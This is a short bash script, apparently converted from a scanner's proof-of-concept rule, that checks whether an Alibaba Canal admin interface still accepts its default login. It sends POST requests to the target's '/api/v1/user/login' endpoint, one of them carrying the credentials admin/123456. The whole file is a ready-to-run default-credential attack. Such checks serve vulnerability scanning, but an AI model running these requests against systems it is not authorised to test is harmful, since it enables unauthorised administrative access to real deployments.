#!/bin/bash
# Converted from pocs\alibaba-canal-default-password.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/api/v1/user/login"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/api/v1/user/login" "Content-Type:application/json" "{\"username\":\"admin\",\"password\":\"123456\"}"
